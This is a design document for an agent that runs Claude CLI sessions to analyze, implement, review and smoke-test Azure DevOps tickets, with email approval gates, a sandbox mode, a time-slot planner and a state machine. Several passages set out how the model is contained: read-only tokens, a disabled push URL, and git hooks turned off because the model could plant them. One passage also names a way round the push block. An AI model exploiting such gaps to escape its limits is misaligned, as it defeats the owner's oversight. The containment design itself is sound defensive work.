# Ticket Agent — Design

An always-on agent that works the Azure DevOps tickets assigned to one developer (the **owner**). It covers the whole routine: analyze, estimate, implement, review, smoke test, PR, merge, resolve and log hours. The owner approves at two gates by email. The agent runs on a Windows 11 laptop during a configured run window (e.g. weekdays 08:00–19:00).

> **Status:** draft v0.6 (M3 built and tested on macOS, not yet run on the runner: smoke test in Chrome against the ticket's acceptance criteria, with the app started from the ticket's worktree; see [Smoke test (M3)](#smoke-test-m3); open items 31–36 are the runner checks). M2 (sandbox mode with a local mailbox: implement, review and fix in the agent's own worktrees, no push) is built and tested, and its shell isolation was verified live on macOS; it has not yet reached a clean review on a real ticket on the runner. The checks under [Verified on the runner laptop](#verified-on-the-runner-laptop) were done by hand. Everything listed under [Open items](#open-items) is still unverified.
>
> **Language:** the agent's code, docs, comments, logs and prompts are in English. Input and output languages are configurable (see [Languages](#languages)).
>
> **Client-agnostic:** organization, project, repository, mailbox and URL values live only in `config.local.json`, which is git-ignored. Code and docs may name tools (Azure DevOps, GitHub, Microsoft 365, Figma, Kaspersky, Chrome), never a client, product or employer.

## Glossary

| Term | Meaning |
|---|---|
| Owner | The developer this install works for. Exactly one per install. |
| Project repo | The code repository the tickets are about, hosted on the code host (GitHub in the first profile). Not this agent's repo. |
| Base branch | The project repo branch every ticket branch starts from and merges into (`codeHost.git.baseBranch`). |
| Gate | A point where the agent stops and waits for the owner's email reply. |
| Sandbox | A mode where every work-item write is recorded locally instead of being sent. See [Sandbox mode](#sandbox-mode). |
| Range | A ticket's planned working time: one start and one finish. |
| Run | One `claude -p` process executing one phase, then exiting. |

## Quick path

1. Every `polling.intervalSeconds` the orchestrator checks Azure DevOps for new tickets assigned to the owner and checks Outlook for replies to its emails.
2. For a new ticket it runs `claude -p` to analyze it: ticket, user story, related emails, code and Figma.
3. The time-slot planner proposes the next free, non-overlapping range inside the owner's work blocks (e.g. 09:00–11:00). The agent emails the owner the **estimate, the proposed range and open questions**, then waits. *(Gate 1)*
4. After approval it implements, then loops review → fix until a review comes back clean. Then it runs local smoke tests in Chrome, and if those find problems it goes back to fixing.
5. It opens the PR and emails the owner the **PR, smoke-test evidence, hours and range**, then waits. *(Gate 2)*
6. After approval the orchestrator, not the model, merges into the base branch, sets the ticket to Resolved and logs the hours and range.

## Principles

| Principle | Why |
|---|---|
| **The model proposes; deterministic code acts** | The orchestrator drives every state transition. It performs the merge, the state changes and the hour logging, and only after an approval it has verified. The model never holds merge or write permissions on DevOps. |
| **Runs, not a long-lived chat** | Each phase is one `claude -p` run that exits. Waiting costs nothing, and the next phase resumes with `--resume <session_id>`. |
| **Durable inbox for events** | Every trigger becomes a row in the inbox table, deduped by source id, so no event is lost. Delivery is at-least-once: a worker leases an event and marks it complete once its effects are durable; an event left incomplete by a crash is handed out again (lease expiry, or at startup under the owner lock). Handlers are idempotent, keyed by the event's source id, so a replay never does the work twice. A failed attempt keeps the event leased for a capped exponential delay (1 min, 5 min, 15 min, then 1 h); on the last attempt (5, the inbox's cap, the only one) the worker blocks the ticket behind a `RETRY` gate. An event whose fifth claim never finished is dead-lettered instead of replayed forever, and every dead letter also blocks its ticket and reaches the owner: none is silent. `complete` and `fail` take the claim, so a worker whose lease was re-claimed by another can no longer complete the event. A failure of a shared dependency is not the event's: when the agent's clone cannot be synced (step `sync-repo`), the event gets its attempt back (`postpone`, claim-checked like `fail`) and the worker pauses claiming of sync-needing events with the same backoff, while gate replies are still claimed (`claimNext` takes an optional `onlyKinds` filter), so an outage of up to a day never blocks or dead-letters tickets; after a day the attempts are spent again (see [Analyze](#phases-each-one-is-a-claude--p-run)). An event whose run was killed by shutdown is also postponed with its attempt given back. |
| **Least privilege** | Native Windows has no sandbox. Explicit tool allowlists, hooks and a dedicated Chrome profile set the limits. |
| **Start quiet** | The agent emails only for: gates, blocks and errors, reassignments, pinned-range overlaps, auth expiry warnings, a long code-host outage, the startup email and the daily digest. |
| **Client-agnostic code** | Client-specific values live in git-ignored config, never in code, docs, commits or committed prompts. |
| **Ports and adapters** | The core only knows six interfaces (work items, code host, mailbox, design source, app runner, notifier). Azure DevOps, GitHub, Microsoft 365 and Figma are adapters chosen by config, so the agent can be reused in other environments by swapping adapters and profiles. |
| **Owner-bound** | The config declares the owner, and every credential must prove it. An install never reads, changes or logs time on anyone else's tickets. See [Owner identity](#owner-identity). |
| **Deterministic scheduling** | The model estimates hours; code assigns ranges from one ledger. The planner never creates an overlap. See [Time-slot planner](#time-slot-planner). |

## Context: branches and environments (first profile)

In the first profile, every ticket branch starts from `develop` on the code host and merges back into it. The owner's clone has **two remotes**: the code-host repo (`codeHost.git.remote`), where ticket branches and PRs live, and a downstream mirror whose `develop` feeds the DEV pipeline. People promote merged code to the mirror by hand; that, and every later environment, is outside this agent's scope.

| Branch | Feeds |
|---|---|
| `<remote>/develop` | Base branch for tickets; copied by hand to the mirror's `develop` → DEV environment |
| `qa` | QA environment |
| `main` | Production |

The agent only touches ticket branches (`codeHost.git.branchPattern`, e.g. `reqs/{id}_{slug}`) and merges PRs into the base branch. It never pushes to a branch in `codeHost.git.protectedBranches`, and never pushes anything to a remote in `codeHost.git.protectedRemotes` (the mirror), whatever the branch. Config validation refuses a `remote` that is also a protected remote.

The owner's clone is their own working copy, with their own worktrees. The agent never switches its branch, never writes to it, never fetches into it, and never adds worktrees to it (`git worktree add` would write into its `.git`). The agent works in **its own clone** under `workspace/<owner-hash>/clone` (see [Storage layout](#storage-layout-all-git-ignored)):

- Created once with `git clone --no-checkout --origin <codeHost.git.remote> <codeHost.clone.url>`, so it has a single remote; the downstream mirror does not exist in it.
- With `codeHost.clone.reference` (e.g. the owner's clone), objects are borrowed with `--reference-if-able <path> --dissociate`: git only reads the reference, and `--dissociate` copies what it borrowed, so the agent's clone never depends on it.
- Before every analysis: `fetch <remote> <baseBranch>`, then `checkout --force --detach <remote>/<baseBranch>` and `clean -fdx`. The analysis always reads the current base, never another ticket's branch. A clone whose remote URL no longer matches the config is refused.
- A clone a crash left half-made is deleted and cloned again, only after checking that the folder lies inside `workspace/<owner-hash>/`, and only when git says the repository itself is broken: `git remote get-url <remote>` fails with a stderr git prints only for that (`not a git repository`, `invalid gitfile`, `bad config line/file`, HEAD missing or unreadable), and `git rev-parse --git-dir` does not find the folder's own `.git`. Any other failure stops with an error and keeps the folder: dubious ownership (`safe.directory`), permission or lock errors, any other exit 128, git missing from PATH, a probe that timed out or was aborted, or a valid repo that merely lacks the remote. Deleting would cost a full re-clone for a problem that is not the clone's; the error is a failed sync, so the worker treats it as a repo outage. The delete retries briefly (an antivirus scan may hold a file).
- Before fetch and before checkout, every `*.lock` file under the clone's `.git` (`index.lock`, `HEAD.lock`, `shallow.lock`, `packed-refs.lock`, locks under `refs/`; `objects/` is skipped) is removed and logged (`clone.stale-lock-removed`). One worker, and no git child is running at that point, so a lock there is always left by a killed git. Each removal retries briefly; one that still fails is logged (`clone.stale-lock-remove-failed`) and the sync goes on (the git step that needs the lock then fails and says why).
- fetch and checkout run with `-c gc.auto=0 -c maintenance.auto=false`, so no background `git gc --auto` or `git maintenance` is left holding a lock (e.g. `packed-refs.lock`) when the next sweep runs.
- A git whose kill (timeout or shutdown) did not make it exit is reported: its error says the process may still be running and the log has `clone.kill-failed`.
- git runs with `GIT_TERMINAL_PROMPT=0` and `GCM_INTERACTIVE=never`, so an unattended run fails instead of waiting for credentials in a terminal or a credential-manager window. Checkout and clean get 10 minutes, fetch 10, clone 30.
- `codeHost.clone.url` may not carry credentials (`user@` / `user:token@`): config validation refuses it. git stderr reaches errors, logs, `last_error` and emails only as a short excerpt with URL credentials and registered secrets redacted.
- **Push block (M2).** On every sync, before the fetch, the clone's push URL is set to `no-push://disabled` (`git config --replace-all remote.<remote>.pushurl`) and read back, any remote other than `<remote>` is removed (`clone.extra-remote-removed`), and local `url.*` rewrites (`insteadOf` / `pushInsteadOf`, which could map the push URL back to a real one) are dropped (`clone.url-rewrite-removed`). A plain `git push <remote>` then fails inside git ("remote helper 'no-push'"). This stops accidental and plain pushes only: a push to an explicit URL never reads the push URL (see [Shell runs](#shell-runs-layered-isolation)). Fetching is unaffected. M4 will push with an explicit URL from the orchestrator, never through the remote.
- **No hooks in the orchestrator's git calls (M2).** A model with a shell can write hooks into the shared `.git/hooks`; every fetch, checkout and worktree command the orchestrator runs passes `-c core.hooksPath=<workspace>/.no-hooks` (a folder that does not exist), so none of them runs.
- **Worktrees (M2).** One worktree per ticket under `workspace/<owner-hash>/worktrees/<ticket-id>`, added from this clone (`git -C <clone> worktree add`), never from the owner's checkout. See [Implement, review and fix](#implement-review-and-fix-m2).

## Architecture

```
 Task Scheduler (at logon)                        Runner laptop (Windows 11)
        │
        ▼
 ┌─────────────────────────── Orchestrator (Node.js / TypeScript) ───────────────────────────┐
 │  Pollers ──► Inbox (SQLite) ──► Worker (1 active run) ──► claude -p ... --resume <id>      │
 │   • Work items: new assignments    • dedupe by source id       • phase prompts + skills    │
 │   • Mailbox: gate replies          • ticket state machine      • reviewer subagents        │
 │   • Timers: auth check, digest     • run-window enforcement    • Claude in Chrome          │
 │                                                                                            │
 │  Actions (deterministic): send gate email · merge PR · set ticket state · log hours        │
 └────────────────────────────────────────────────────────────────────────────────────────────┘
        │ outbound only                     │                         │
   Azure DevOps (board)          GitHub (project repo)        Microsoft Graph (owner mailbox)
```

### Components

| Component | Decision |
|---|---|
| Orchestrator | Node.js + TypeScript (Node 22+). Developed on macOS and runs unchanged on Windows. |
| Agent runtime | Spawns `claude -p` (not the Agent SDK). It is the only path verified with `--chrome` headless on the runner. Revisit the SDK once it supports Chrome. |
| State store | SQLite (`node:sqlite`) at `data/<owner-hash>/state.db`. Tables: `inbox`, `tickets`, `runs`, `approvals`, `time_slots`, `sandbox_writes`. |
| Configuration | `config.example.json` (committed, placeholders only) and `config.local.json` (git-ignored, real values). Validated at startup against a schema. See [Configuration and adapters](#configuration-and-adapters). |
| Time-slot planner | Deterministic module over the `time_slots` table. |
| Scheduling | Task Scheduler starts the orchestrator at logon. The orchestrator enforces `schedule.runWindow` itself, and a date in `schedule.holidays` (local date in `timezone`) counts as outside the window all day: nothing is polled or started. |
| Deployment | `git pull` from the private repo and restart. No inbound ports. |
| Monitoring | Outbound email (startup, gates, errors, digest at `schedule.digestAt`) plus JSONL logs per ticket. Read them over RDP when needed. Liveness: the outbound [heartbeat](#heartbeat) status file. |

### Storage layout (all git-ignored)

```
data/<owner-hash>/         # the model is denied every file tool here (open item 12)
  state.db                 # inbox, tickets, runs, approvals, time_slots, sandbox_writes
  secrets/<name>.dpapi     # DPAPI blobs
  mailbox/outbox/          # local mailbox: emails the agent "sent" (.html + .json)
  mailbox/replies/         # local mailbox: the owner's replies, written by `reply`
  logs/<ticket-id>.jsonl   # one line per run: cost, turns, result
  artifacts/<ticket-id>/   # M3: smoke-<n>/ per smoke run (result, app output, screenshots)
workspace/<owner-hash>/    # outside data/ so model runs can work there
  clone/                   # the agent's own clone (M1: analysis at the base branch)
  worktrees/<ticket-id>/   # M2: one git worktree per ticket, from the agent's clone
```

## Configuration and adapters

The core depends on ports; config picks one adapter per port. To reuse the agent in another environment, write a new profile, and write a new adapter only where the tool changes.

| Port | Responsibility | First adapter | Possible later adapters |
|---|---|---|---|
| `WorkItemTracker` | Find assigned tickets, read ticket + user story + attachments, set state, log hours and range, comment | Azure DevOps (REST + official MCP for model reads) | Jira, GitHub Issues |
| `CodeHost` | Clone, branch, open PR, merge PR, read PR status | GitHub (`gh`) | Azure Repos, GitLab |
| `ApprovalMailbox` | Send gate emails, read and verify replies, search related threads | Local files (`mailbox.adapter = "local"`); Microsoft Graph waits on admin consent (open item 1) | Microsoft Graph, Outlook Web via Chrome |
| `DesignSource` | Resolve design links in a ticket to frames and screenshots | Figma MCP | None needed |
| `AppRunner` | Start, health-check and stop the app locally for smoke tests | Command lists from config | Docker Compose |
| `Notifier` | Startup, errors, blocks, reassignments, auth warnings, daily digest | Same as `ApprovalMailbox` | Teams, Slack |
| `StatusPublisher` | Publish the [heartbeat](#heartbeat) status file | GitHub REST Contents API, own fine-grained PAT | Any outbound store the owner can read |

Model-facing tools (MCP servers) are also generated from config: the orchestrator writes a per-run `--mcp-config` file from the active profile, so no server URL or org name is committed.

### Config shape (`config.example.json`, placeholders)

```jsonc
{
  "profile": "example",
  "forbiddenTerms": ["<client-name>", "<product-name>", "<employer-name>"],   // commit and push hooks reject these; real values only in config.local.json
  "forbiddenTermsBinaryAllow": [],                                             // globs of binary files the hooks may skip (paths still checked)
  "timezone": "<iana-timezone>",                    // e.g. "UTC"; all ranges and slot= values are in this zone
  "sandbox": true,                                  // REQUIRED, no default: true records work-item writes locally; false sends them
  "owner": {
    "email": "<owner@domain>",                      // must match the DevOps and Graph identities
    "githubAccount": "<gh-login>"                   // must match the active gh account
  },
  "language": {
    "work": "<lang>",                               // e.g. "en": tickets read; ticket comments, PR text, commit messages written
    "owner": "<lang>",                              // gate emails, digest, alerts; defaults to language.work
    "dateFormat": "yyyy-MM-dd HH:mm"                // display only
  },
  "workItems": {
    "adapter": "azure-devops",
    "organizationUrl": "https://dev.azure.com/<org>",
    "project": "<project>",
    "query": "assigned-and-new",                    // a named query, never raw WIQL; code always adds [System.AssignedTo] = owner.email
    "states": { "new": "New", "active": "Active", "resolved": "Resolved" },
    "fields": {                                     // reference names; verified at startup against the process fields API
      "originalEstimate": "Microsoft.VSTS.Scheduling.OriginalEstimate",
      "remainingWork": "Microsoft.VSTS.Scheduling.RemainingWork",
      "completedWork": "Microsoft.VSTS.Scheduling.CompletedWork",
      "startDate": "Microsoft.VSTS.Scheduling.StartDate",
      "finishDate": "Microsoft.VSTS.Scheduling.FinishDate"
    },
    "auth": { "method": "pat", "secretRef": "dpapi:azdo", "expiresAt": "<yyyy-MM-dd>" }   // see DevOps authentication; expiresAt set by hand
  },
  "codeHost": {
    "adapter": "github",
    "repo": "<org>/<repo>",
    "clone": { "url": "<clone-url>", "reference": "<path>" },  // the agent's own clone; reference (optional) is only read
    "git": {
      "remote": "<remote>",                         // where ticket branches go and the base branch is read from; required by the workflow
      "baseBranch": "develop",
      "protectedBranches": ["develop", "qa", "main"],
      "protectedRemotes": ["<mirror-remote>"],      // never pushed to, whatever the branch
      "branchPattern": "reqs/{id}_{slug}"         // {id} required; {slug}: ASCII slug of the title, at most 40 chars
    }
  },
  "mailbox": {                                      // "local" (files under data/, `reply` command) or, once consented, "graph":
    "adapter": "local",                             // { "adapter": "graph", "tenantId", "appId", "subjectPrefix", "auth": { "secretRef" } }
    "subjectPrefix": "[Ticket Agent]"
  },
  "agent": { "command": "claude", "runTimeoutMinutes": 30, "implementTimeoutMinutes": 90, "smokeTimeoutMinutes": 45, "loginWarnDays": 3 },   // command: "claude" or a full path (on the runner: the full path of claude.exe); optional "model"; runTimeoutMinutes bounds analyze and review, implementTimeoutMinutes implement and fix, smokeTimeoutMinutes (M3) the smoke run
  "design": { "adapter": "figma-mcp" },
  "app": {                                          // M3: how the AppRunner starts the project app from the ticket's worktree; see App runner (M3)
    "setup": [                                      // run in order before any start entry; each must exit 0
      { "name": "<frontend>-packages", "cmd": "<install command>", "cwd": "<dir in the repo>", "env": {}, "timeoutMinutes": 15 }
    ],
    "start": [                                      // long-running processes, started in order, each healthy before the next
      { "name": "<backend>", "cmd": "<start command>", "cwd": "<dir in the repo>",           // cwd: relative to the worktree, no ".."
        "env": { "ASPNETCORE_ENVIRONMENT": "<environment>", "ASPNETCORE_URLS": "https://localhost:<port>" },   // a map, never "VAR=x cmd"
        "healthUrl": "https://localhost:<port>/<health>", "startupTimeoutMinutes": 10 },
      { "name": "<frontend>", "cmd": "<start command>", "cwd": "<dir in the repo>",
        "env": { "SSL_CRT_FILE": "<path to the dev cert>", "SSL_KEY_FILE": "<path to the dev cert key>" },
        "healthUrl": "https://localhost:<port>", "startupTimeoutMinutes": 10, "ports": [] }   // ports: extra listeners to check (optional)
    ],
    "smoke": {
      "baseUrl": "https://localhost:<port>",        // origin must equal one start entry's healthUrl origin
      "screenshotDirs": ["<absolute dir where the Chrome extension saves screenshots>"]   // open item 31; empty: no screenshots copied
    }
  },
  "stack": {
    "summary": "<backend> + <frontend>",            // injected into analyze/implement prompts
    "testCommands": ["<test command>"]              // run by the orchestrator in the worktree before each review (sh -c / cmd.exe /c, never PowerShell)
  },
  "polling": { "intervalSeconds": 300 },
  "schedule": {
    "runWindow": { "days": ["mon", "tue", "wed", "thu", "fri"], "start": "08:00", "end": "19:00" },  // when the agent runs
    "noNewPhaseAfter": "18:30",
    "startupEmail": true,                           // sent once each time the process starts (a daily timer is open item 24)
    "startupGraceMinutes": 15,
    "authCheckAt": "08:05",                         // reserved, still accepted: the Claude login is checked at startup and every 24 h
    "digestAt": "18:55",
    "workDays": ["mon", "tue", "wed", "thu", "fri"],                                             // when the owner works (planning)
    "workBlocks": [{ "start": "09:00", "end": "13:00" }, { "start": "14:00", "end": "18:00" }],
    "holidays": [],                                 // "yyyy-MM-dd"
    "slotGranularityMinutes": 30
  },
  "auth": { "expiryWarnDays": 3 },
  "heartbeat": {                                    // optional; see Heartbeat. Disabled: nothing runs and placeholders are allowed
    "enabled": false,
    "repo": "<owner>/<status-repo>",                // a PRIVATE GitHub repo that holds only status files
    // "path": "status/<owner-hash>.json",          // optional; this is the default. Relative, no ".." segments
    "intervalSeconds": 900,                         // 60–3600, default 900
    "auth": { "secretRef": "dpapi:heartbeat", "expiresAt": "<yyyy-MM-dd>" }   // fine-grained GitHub PAT; expiresAt set by hand
  },
  "workflow": {
    "maxAnswerRounds": 3,                           // Gate 1 answer rounds (paid re-analyses) before APPROVE or REJECT is required
    "maxReviewRounds": 5,                           // review rounds with findings (each followed by a fix) before BLOCKED
    "maxFixCycles": 3,                              // M3: failed smoke tests (each followed by fix and review) before BLOCKED
    "maxOwnerChanges": 5, "worktreeRetentionDays": 7,   // reserved for M4+, still accepted
    "reviewBlockingSeverity": "major",              // blocker | major | minor | nit: findings at or above it make a review not clean
    "testTimeoutMinutes": 20,                       // bound for each stack.testCommands entry
    "maxTurns": { "analyze": 40, "implement": 120, "review": 40, "smoke": 60, "pr": 20 }
  }
}
```

Secrets are never in config, only `secretRef` pointers. On the runner they are `dpapi:<name>`, resolved through Windows DPAPI and stored with `ticket-agent secret set <name>` under `data/<owner-hash>/secrets/`. For development on macOS, `env:<VAR>` reads an environment variable instead.

DPAPI is called in-process through the `@primno/dpapi` native addon (N-API prebuilds calling `CryptProtectData` / `CryptUnprotectData`, CurrentUser scope), not through a child process. The first version spawned PowerShell for this, and the runner's endpoint protection blocks PowerShell launched from a Node script, so `secret set` and secret resolution could not run. Each `<name>.dpapi` file holds the raw DPAPI blob. The optional entropy is `ticket-agent/v1/<name>`, so a blob copied under another name does not decrypt; it is derived from public values and is not a defence against another process of the same Windows user (open item 12). A file that does not decrypt is reported with a request to re-run `secret set <name>`. `secret set` reads the value back through the same backend before it reports success.

Startup validation fails fast and lists every problem: schema errors, values in the fields the agent uses (the M0 ones, plus `codeHost.clone`, `codeHost.git.remote`, `stack.summary`, every `stack.testCommands` entry and, from M3, every string under `app`) that are still `<placeholders>`, the `app` rules under [App runner (M3)](#app-runner-m3), a `codeHost.git.branchPattern` without `{id}` or with characters outside letters, digits, `/ _ . -`, `{id}` and `{slug}` (the `heartbeat` values too, once `heartbeat.enabled` is true), and `workItems.fields` reference names that don't exist in the project (checked against the DevOps fields API; a missing name stops startup, because later milestones write to those fields).

### DevOps authentication

The orchestrator authenticates to Azure DevOps with a **personal access token (PAT)**.

| Aspect | Decision |
|---|---|
| Transport | HTTP Basic auth: empty user name, PAT as the password. |
| Scopes, M0 | **Work Items: Read**. It covers the WIQL, work-item batch and fields calls; `connectionData` (identity) needs no specific scope. |
| Scopes, M1 on | **Work Items: Read & write**, for state, estimate, range and hours writes. Replace the M0 token when M1 starts. |
| Model-facing MCP | Gets its own PAT with **Work Items: Read** only, so the model never holds write scope. |
| Storage | `dpapi:azdo` (see above). Never in config, never logged. |
| Expiry | Set by hand: the owner copies the expiry date shown when the PAT was created into `workItems.auth.expiresAt` (`yyyy-MM-dd`). Startup refuses an expired PAT and warns from `auth.expiryWarnDays` days before. While running, the poller re-checks it every tick: a warning at most once a day, and on expiry it logs `auth.pat-expired` and stops polling. A 401/403 while polling logs `auth.failed` and backs off exponentially, up to an hour. The email alert joins in M5. |
| Rotation | Create the new PAT, run `secret set azdo`, update `expiresAt`, restart. |

### Sandbox mode

`sandbox` is required and has no default: leaving it out is a config error, never live mode. The top level of the config is strict, so a misspelt key (`"sandbx"`) fails validation instead of being ignored. `start` logs the mode (`orchestrator.mode`), and `check` and `status` print it.

With `"sandbox": true`, nothing the agent does reaches the work-item tracker's write API: in sandbox mode the live writer is never even constructed. Every write the workflow makes (state, Original Estimate, Start/Finish, completed hours, comments) goes to the `sandbox_writes` table and the log (`sandbox.write`; comment bodies are stored, not logged). Reads (polling, ticket detail, owner checks) still go to the tracker with the read-only PAT. `ticket-agent status` lists the recorded writes per ticket. Gate emails say they come from a sandbox run.

Use it to debug the workflow on real tickets without touching the board. Together with the local mailbox and, from M2, worktrees in the agent's own clone with no push, a sandbox run changes nothing outside the runner.

### Languages

The agent's own code, docs, comments, logs and prompts are always in **English**. The language of what it reads and writes outside its repo is configured per profile.

| Setting | Applies to |
|---|---|
| `language.work` | Expected language of tickets, user stories and related emails (a hint for the model, which still reads any language). Language of everything the project team sees: ticket comments, PR title and description, commit messages. |
| `language.owner` | Gate emails, startup email, daily digest and alerts. Defaults to `language.work`. |
| `language.dateFormat` | How dates are displayed in emails and comments. Values written to DevOps fields are always UTC ISO 8601. |
| Gate reply keywords | Accepted in English and in `language.owner`, e.g. `APPROVE` or its translation. Defined per language in `locales/<lang>.json`. |
| Code in the project repo | Not configured: identifiers, comments and UI copy follow the project repo's existing conventions, which the model reads during analysis. |

Prompts stay in English and end with an explicit instruction such as "Write the output in {language.work}". Adding a language means adding one `locales/<lang>.json` file with email templates and keywords.

### Owner identity

The code can be shared with a teammate; one install never acts on another person's work.

| Check | When | On failure |
|---|---|---|
| `owner.email` equals DevOps `connectionData.authenticatedUser` and Graph `/me` (Graph adapter only; the local mailbox lives in the owner's data directory); `owner.githubAccount` equals the active `gh` account | At startup and after every token refresh | Refuse to start; log the mismatch |
| Code adds `[System.AssignedTo] = owner.email` to every work-item query, whatever `workItems.query` says | Every poll | — |
| The ticket is still assigned to the owner | Before **every** write (state, hours, range, comment) and before each phase | Ticket → `REASSIGNED` (see state machine) |
| Gate replies come only from `owner.email` | Every reply | Ignore and log |
| Per-owner storage under `data/<owner-hash>/` | Always | — |

DPAPI-protected secrets are bound to the Windows user who created them, so a copied `data/` or config folder is useless on someone else's account. Every teammate signs in with their own DevOps, Graph, GitHub and Claude accounts, and the agent can only act on what those accounts can reach.

## Time-slot planner

The planner turns hour estimates into non-overlapping ranges. In the first profile a range is the work item's **Start Date** and **Finish Date**: one continuous range per ticket.

| Rule | Behavior |
|---|---|
| Ledger | `time_slots(ticket_id, start, finish, hours, status, pinned, written_start, written_finish)`. `status` is `proposed`, `reserved` or `logged`; `pinned` marks a range the owner set by hand; `written_*` are the values the agent last wrote to the ticket. The ledger is the only source of truth for ranges, shared by all workers. |
| Occupied time | Every `proposed`, `reserved`, `logged` or pinned range. |
| Hours | Range arithmetic rounds hours up to `schedule.slotGranularityMinutes`. The effort fields (`OriginalEstimate`, `CompletedWork`) always store the raw hours. |
| Allocation | Append-only: `start` = the first moment at or after `max(now, end of the latest occupied range)` that falls inside a work block on a work day and not on a holiday, rounded up to the grid. `finish` = `start` + hours, counting only time inside work blocks. Gaps are filled only by re-pack. |
| Fixed ranges | A range is fixed (never moved by re-pack) if it is pinned, `logged`, or `reserved` with `start` ≤ now (work on it may have begun). |
| One range per ticket | If the hours cross the gap between blocks or the end of the day, `finish` moves past the gap (e.g. 3 h from 17:00 → finish 11:00 next work day). The effort fields keep the real hours, so the gap is not counted as work. |
| Proposals stay inside work blocks | The planner only proposes ranges inside `schedule.workBlocks`. Only the owner can set times outside them. |
| Gate 1 | The range is shown as `proposed`. On `APPROVE`, if the proposed start is already in the past, the range is allocated again first. It then becomes `reserved` and the orchestrator writes `OriginalEstimate`, `StartDate` and `FinishDate` on the ticket. |
| Manual override | The owner can set any range, including before the first block or after the last one, in two ways: (1) a gate reply with `slot=yyyy-MM-dd HH:MM` (pins the start, finish computed) or `slot=yyyy-MM-dd HH:MM-HH:MM` (pins both); (2) editing Start/Finish Date directly in DevOps. Times are in `timezone`. Before each re-pack the orchestrator reads the current dates, and any ticket whose `written_*` are set and whose Start/Finish differ from them (compared in UTC, to the minute) becomes **pinned** to the values found. (Revision authors can't be used: the agent writes with the owner's own credentials.) Dates already on a ticket before the agent first wrote it are not pins: Gate 1 shows them next to the proposed range, and `APPROVE` overwrites them unless the reply carries `slot=`. |
| Own hours change | A change to a ticket's own hours (`hours=<n>`) always recomputes that ticket's own finish, even when its range is fixed. The overlap check runs only against other tickets' fixed ranges. |
| Re-pack | Runs after any change: a new estimate, `hours=<n>` or `slot=` at a gate, a new pin, a released range. Fixed ranges never move. All other ranges are placed again, in their original order, into the first free gap that fits. Moved `reserved` ranges get their Start/Finish rewritten on the ticket, after the owner check, and `written_*` is updated. |
| Overlaps with fixed ranges | If a change (an owner pin, or new hours on a ticket) would make a range overlap a fixed range, the planner writes nothing for the affected tickets and emails the owner the conflict to resolve with `slot=` or a DevOps edit. It never edits a pinned range. |
| Logging | On Resolved: final `FinishDate`, `CompletedWork` = raw hours, `RemainingWork` = 0, status `logged`. |
| Time zone | Ranges are computed in `timezone` and sent to DevOps as UTC. The DevOps web UI converts them back to each viewer's local time. |

**Implemented in M1:** the ledger, append-only allocation (grid, work blocks, work days, holidays, time zone and DST: a block boundary that falls in a DST gap moves forward by the gap, one in an overlap is its first occurrence), re-allocation at `APPROVE` when the proposed start has passed, and release on `REJECT` / `REASSIGNED`. **Not yet:** re-pack, pins read back from the tracker, `slot=` (a reply carrying it is refused with a notice, never silently ignored), and the overlap email.

Example (work blocks 09:00–13:00 and 14:00–18:00, both tickets planned the day before): Ticket A, 2 h → 09:00–11:00. Ticket B, 3 h → 11:00–15:00 (2 h before the lunch gap, 1 h after). If that morning, before 11:00, A's hours change to 3 h: A becomes 09:00–12:00 and B, not yet started, shifts to 12:00–16:00. After 11:00, B's range is fixed, so A's new finish would overlap it: the planner moves nothing and emails the owner the conflict.

## Ticket state machine

The orchestrator drives every transition. Each run returns structured JSON, and the orchestrator decides the next state from it.

- **Terminal states:** `RESOLVED`, `REJECTED`, `REASSIGNED`.
- **Waiting states:** `AWAITING_ESTIMATE`, `SMOKE_PASSED` (M3, until M4 picks it up), `AWAITING_MERGE`, `BLOCKED`.
- **Working states:** every other state.

```
NEW ─► ANALYZING ─► AWAITING_ESTIMATE ─┬─ answers ──► ANALYZING
                                       ├─ REJECT ───► REJECTED
                                       └─ APPROVE
                                             ▼
        ┌──────────────────────────── IMPLEMENTING
        │                                   ▼
        │   ┌──────────────► REVIEWING ──clean──► SMOKE_TESTING ──pass──► SMOKE_PASSED ─(M4)─► OPENING_PR ─► AWAITING_MERGE
        │   │                   │ findings            │ failed                                                         │
        │   │                   ▼                     ▼                                                                 ├─ CHANGES ─► FIXING
        │   └────────────── FIXING ◄──────────────────┘                                                                 └─ APPROVE
        │                                                                                                                    ▼
        │                                                                                                 MERGING ─► RESOLVED
        │
 Any non-terminal state except BLOCKED ─► BLOCKED ──RETRY──► state it was blocked in
 Any non-terminal state except MERGING and BLOCKED ─► REASSIGNED (terminal)
```

| From → To | Trigger | Side effect |
|---|---|---|
| `NEW → ANALYZING` | Poller found a new assignment | None. Analysis is read-only. |
| `ANALYZING → AWAITING_ESTIMATE` | Analyze run returned a result | Planner adds a `proposed` range; Gate 1 email sent |
| `AWAITING_ESTIMATE → ANALYZING` | Reply with free-text answers | Re-analysis resumes the analyze session |
| `AWAITING_ESTIMATE → REJECTED` | `REJECT <reason>` | Range released, re-pack; ticket state unchanged; terminal |
| `AWAITING_ESTIMATE → IMPLEMENTING` | `APPROVE` | Ticket → **Active**; range → `reserved`; write Original Estimate + Start/Finish; the implement phase is enqueued in the same transaction (it creates the worktree and branch) |
| `IMPLEMENTING → REVIEWING` | Implement run finished and verified | Commits on the ticket branch; review enqueued |
| `REVIEWING → FIXING` | Review returned findings at or above `reviewBlockingSeverity`, or a test command failed | Review-round counter +1; fix enqueued |
| `FIXING → REVIEWING` | Fix run finished and verified | New commits (none needed for a review fix with only failing tests); review enqueued |
| `REVIEWING → SMOKE_TESTING` | Review clean: no finding at or above the threshold and every test command passed | M2: "Review clean" notice; the ticket waits here. M3: the smoke phase is enqueued in the same transaction, and no separate notice is sent (its content moves into "Smoke passed") |
| `SMOKE_TESTING → FIXING` | Smoke verdict `failed` (a criterion `fail`, a blocking issue, or an app process that exited during the run) and fewer than `maxFixCycles` fix cycles | Fix-cycle counter +1; fix enqueued with the failed criteria and issues |
| `SMOKE_TESTING → SMOKE_PASSED` | Smoke verdict `passed` (M3) | Screenshots and result under `artifacts/<ticket-id>/smoke-<n>/`; "Smoke passed" notice to the owner; the ticket waits for M4 |
| `SMOKE_PASSED → OPENING_PR` | M4 picks it up | Defined in M4 |
| `OPENING_PR → AWAITING_MERGE` | PR created, or on re-entry the existing PR updated by pushing to its branch | Gate 2 email sent with the recomputed range |
| `AWAITING_MERGE → FIXING` | `CHANGES <text>` | Owner-change counter +1 (limited by `maxOwnerChanges`, not by `maxFixCycles`) |
| `AWAITING_MERGE → MERGING` | `APPROVE` (optionally `hours=<n>`, `slot=...`) | If hours or slot changed: recompute the range and re-pack before merging. An overlap with another fixed range never blocks the merge: the computed range is logged and the overlap is emailed to the owner. |
